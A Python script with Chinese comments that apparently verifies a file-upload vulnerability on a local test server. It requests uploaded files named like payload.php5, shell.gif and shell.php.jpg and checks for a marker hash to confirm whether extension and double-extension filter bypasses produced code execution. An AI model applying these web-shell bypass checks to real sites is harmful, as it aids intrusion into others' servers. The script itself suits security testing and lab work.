#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
测试上传文件的执行
"""

import requests

# 禁用SSL警告
requests.packages.urllib3.disable_warnings()

# 测试的文件列表
test_files = [
    'payload.php',
    'payload.php5',
    'payload.phtml',
    'shell.gif',
    'shell.jpg',
    'shell.png',
]

base_url = 'http://127.0.0.1:8080/uploads/'

# 预期的 md5('uploaded') = '1a79a4d60de6718e8e5b326e338ae533'
expected_md5 = '1a79a4d60de6718e8e5b326e338ae533'

print("=" * 60)
print("测试上传文件的代码执行")
print("=" * 60)
print(f"预期的MD5标记: {expected_md5}")
print()

success_count = 0

for filename in test_files:
    url = base_url + filename
    print(f"[*] 测试: {url}")
    
    try:
        response = requests.get(url, timeout=10, verify=False)
        
        if expected_md5 in response.text:
            print(f"[+] 发现代码执行漏洞!")
            print(f"    文件名: {filename}")
            print(f"    响应内容: {response.text[:200]}")
            success_count += 1
        else:
            print(f"[-] 未检测到执行 (状态码: {response.status_code})")
            if response.text:
                print(f"    响应预览: {response.text[:100]}")
    except Exception as e:
        print(f"[!] 请求错误: {e}")
    
    print()

print("=" * 60)
print(f"测试完成! 共发现 {success_count} 个可执行文件")
print("=" * 60)

# 测试双扩展名文件
print("\n测试双扩展名绕过...")
dual_ext_files = [
    'payload.php.jpg',
    'payload.php.gif',
    'payload.php.png',
    'shell.php.jpg',
    'shell.php.gif',
    'shell.php.png',
]

for filename in dual_ext_files:
    url = base_url + filename
    print(f"[*] 测试: {url}")
    
    try:
        response = requests.get(url, timeout=10, verify=False)
        
        if expected_md5 in response.text:
            print(f"[+] 发现代码执行漏洞! (双扩展名绕过)")
            print(f"    文件名: {filename}")
            print(f"    响应内容: {response.text[:200]}")
            success_count += 1
        else:
            print(f"[-] 未检测到执行 (状态码: {response.status_code})")
    except Exception as e:
        print(f"[!] 请求错误: {e}")
    
    print()
